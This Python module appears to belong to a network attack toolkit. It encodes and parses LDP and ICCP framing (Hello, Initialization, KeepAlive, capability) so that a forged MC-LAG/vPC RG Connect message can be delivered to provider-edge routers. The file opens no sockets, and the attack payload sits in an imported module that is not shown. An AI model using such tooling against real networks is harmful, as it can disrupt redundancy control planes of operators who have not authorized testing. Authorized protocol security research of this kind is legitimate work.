"""LDP framing for the ICCP session of MC-LAG / vPC control abuse, part 2 of 2 (RFC 5036, RFC 5561, RFC 7275).

ICCP runs inside LDP. Two PEs first exchange LDP Hello messages (UDP), then open an LDP session
(TCP) with an Initialization message, a KeepAlive and an ICCP capability advertisement. Only after
that can an ICC message such as RG Connect be sent. This module builds and parses the LDP PDU and
message framing for those steps. It does not open sockets or run the session state machine; the
session driver and the lab are not part of this module.

Layout used:
  LDP PDU:       version (2 octets, 1), PDU length (2, counts everything after this field),
                 LDP identifier = LSR ID (4 octets) + label space (2).
  LDP message:   U-bit and message type (15 bits), message length (2, counts from Message ID),
                 Message ID (4), then parameters.
  Parameter:     U-bit, F-bit, type (14 bits), length (2), value.
  Common Hello:  type 0x0400; hold time (2), T-bit, R-bit, reserved (14).
  IPv4 Transport Address: type 0x0401; IPv4 address (4).
  Common Session Parameters: type 0x0500; version (2), KeepAlive time (2), A-bit, D-bit,
                 reserved (6), PVLim (1), max PDU length (2), receiver LDP identifier (6).
  ICCP capability: type 0x0700 (RFC 7275 section 12.2), value S-bit plus reserved bits.

Two layouts are not quoted directly from the RFC text: the Common Session length (14 octets, from the
field sizes listed above) and the one-octet S-bit value of the ICCP capability. They are marked where
they are used.

Intended only for networks you own or are explicitly authorized to test.
"""

from __future__ import annotations

import ipaddress
import struct
from dataclasses import dataclass

from macabre.attacks.mc_lag_iccp_rg_connect import RgConnect, encode_rg_connect

LDP_VERSION = 1
LDP_PORT = 646
DEFAULT_MAX_PDU = 4096

MSG_HELLO = 0x0100
MSG_INIT = 0x0200
MSG_KEEPALIVE = 0x0201
MSG_CAPABILITY = 0x0202

TLV_COMMON_HELLO = 0x0400
TLV_IPV4_TRANSPORT = 0x0401
TLV_COMMON_SESSION = 0x0500
TLV_ICCP_CAPABILITY = 0x0700

MAX_U16 = 0xFFFF


@dataclass(frozen=True)
class LdpMessage:
    msg_type: int
    message_id: int
    body: bytes  # parameters, without the message header


@dataclass(frozen=True)
class LdpPdu:
    lsr_id: str
    label_space: int
    messages: tuple[LdpMessage, ...]


def _parameter(param_type: int, value: bytes) -> bytes:
    """Parameter with U-bit and F-bit clear."""
    if len(value) > MAX_U16:
        raise ValueError("Parameter value is too long for a 2-octet length.")
    return struct.pack(">HH", param_type, len(value)) + value


def _message(msg_type: int, message_id: int, body: bytes) -> bytes:
    """LDP message with U-bit clear; the length counts the Message ID and the parameters."""
    length = 4 + len(body)
    if length > MAX_U16:
        raise ValueError("LDP message is too long for a 2-octet length.")
    return struct.pack(">HHI", msg_type, length, message_id) + body


def _lsr_id_bytes(lsr_id: str) -> bytes:
    return ipaddress.IPv4Address(lsr_id).packed


def encode_ldp_pdu(lsr_id: str, label_space: int, messages: bytes) -> bytes:
    """Wrap one or more encoded LDP messages in an LDP PDU sent by `lsr_id` with `label_space`."""
    if not 0 <= label_space <= MAX_U16:
        raise ValueError("Label space must be a 16-bit value.")
    body = _lsr_id_bytes(lsr_id) + struct.pack(">H", label_space) + messages
    if len(body) > MAX_U16:
        raise ValueError("LDP PDU is too long for a 2-octet length.")
    return struct.pack(">HH", LDP_VERSION, len(body)) + body


def decode_ldp_pdu(raw: bytes) -> LdpPdu:
    """Parse an LDP PDU. Raise ValueError on a wrong version, a bad length or a truncated message."""
    if len(raw) < 10:
        raise ValueError("PDU shorter than the LDP header.")
    version, pdu_len = struct.unpack_from(">HH", raw, 0)
    if version != LDP_VERSION:
        raise ValueError(f"Unexpected LDP version {version}.")
    if len(raw) != 4 + pdu_len:
        raise ValueError("PDU length field does not match the bytes present.")
    lsr_id = str(ipaddress.IPv4Address(raw[4:8]))
    label_space = struct.unpack_from(">H", raw, 8)[0]
    offset = 10
    messages: list[LdpMessage] = []
    while offset < len(raw):
        if offset + 8 > len(raw):
            raise ValueError("Truncated LDP message header.")
        msg_type, length, message_id = struct.unpack_from(">HHI", raw, offset)
        if msg_type & 0x8000:
            raise ValueError("U-bit set on an LDP message this module does not expect.")
        if length < 4:
            raise ValueError("LDP message length is shorter than its Message ID.")
        end = offset + 4 + length
        if end > len(raw):
            raise ValueError("LDP message runs past the end of the PDU.")
        messages.append(LdpMessage(msg_type & 0x7FFF, message_id, raw[offset + 8 : end]))
        offset = end
    return LdpPdu(lsr_id=lsr_id, label_space=label_space, messages=tuple(messages))


def encode_common_hello(hold_time: int, targeted: bool = False, request_targeted: bool = False) -> bytes:
    """Common Hello Parameters TLV: hold time (2 octets), T-bit, R-bit, 14 reserved bits."""
    if not 0 <= hold_time <= MAX_U16:
        raise ValueError("Hold time must be a 16-bit value.")
    flags = (0x8000 if targeted else 0) | (0x4000 if request_targeted else 0)
    return _parameter(TLV_COMMON_HELLO, struct.pack(">HH", hold_time, flags))


def encode_ipv4_transport(address: str) -> bytes:
    """IPv4 Transport Address TLV, used to tell the peer where to open the LDP session."""
    return _parameter(TLV_IPV4_TRANSPORT, _lsr_id_bytes(address))


def encode_common_session(
    receiver_lsr_id: str,
    receiver_label_space: int,
    keepalive_time: int,
    max_pdu: int = DEFAULT_MAX_PDU,
    pvlim: int = 0,
) -> bytes:
    """Common Session Parameters TLV. Length 14 octets: see the module docstring for the layout."""
    if not 0 < keepalive_time <= MAX_U16:
        raise ValueError("KeepAlive time must be a non-zero 16-bit value.")
    if not 0 <= pvlim <= 0xFF:
        raise ValueError("PVLim must fit in one octet.")
    if not 0 <= max_pdu <= MAX_U16:
        raise ValueError("Max PDU length must be a 16-bit value.")
    if not 0 <= receiver_label_space <= MAX_U16:
        raise ValueError("Label space must be a 16-bit value.")
    value = (
        struct.pack(">HH", LDP_VERSION, keepalive_time)
        + struct.pack(">BBH", 0x00, pvlim, max_pdu)  # A-bit and D-bit clear, reserved bits clear
        + _lsr_id_bytes(receiver_lsr_id)
        + struct.pack(">H", receiver_label_space)
    )
    return _parameter(TLV_COMMON_SESSION, value)


def encode_iccp_capability(advertise: bool = True) -> bytes:
    """ICCP capability TLV. The first value octet holds the S-bit (most significant bit), 1 = advertise.

    The S-bit meaning is from RFC 5561; the capability data is empty for ICCP.
    """
    return _parameter(TLV_ICCP_CAPABILITY, bytes([0x80 if advertise else 0x00]))


def encode_hello(lsr_id: str, label_space: int, message_id: int, hold_time: int, transport: str | None = None) -> bytes:
    """Hello sent over UDP 646. `transport` adds an IPv4 Transport Address TLV when given."""
    body = encode_common_hello(hold_time)
    if transport is not None:
        body += encode_ipv4_transport(transport)
    return encode_ldp_pdu(lsr_id, label_space, _message(MSG_HELLO, message_id, body))


def encode_init(
    lsr_id: str,
    label_space: int,
    message_id: int,
    peer_lsr_id: str,
    peer_label_space: int,
    keepalive_time: int,
    max_pdu: int = DEFAULT_MAX_PDU,
    advertise_iccp: bool = True,
) -> bytes:
    """Initialization message that opens the LDP session over TCP 646."""
    body = encode_common_session(peer_lsr_id, peer_label_space, keepalive_time, max_pdu)
    if advertise_iccp:
        body += encode_iccp_capability(True)
    return encode_ldp_pdu(lsr_id, label_space, _message(MSG_INIT, message_id, body))


def encode_keepalive(lsr_id: str, label_space: int, message_id: int) -> bytes:
    """KeepAlive message with no parameters."""
    return encode_ldp_pdu(lsr_id, label_space, _message(MSG_KEEPALIVE, message_id, b""))


def encode_capability(lsr_id: str, label_space: int, message_id: int, advertise: bool = True) -> bytes:
    """Capability message carrying the ICCP capability with the S-bit set, sent once the session is up."""
    return encode_ldp_pdu(
        lsr_id, label_space, _message(MSG_CAPABILITY, message_id, encode_iccp_capability(advertise))
    )


def encode_iccp_rg_connect(lsr_id: str, label_space: int, message: RgConnect) -> bytes:
    """Send an ICC RG Connect inside an LDP PDU. The ICC header is already an LDP message header."""
    return encode_ldp_pdu(lsr_id, label_space, encode_rg_connect(message))
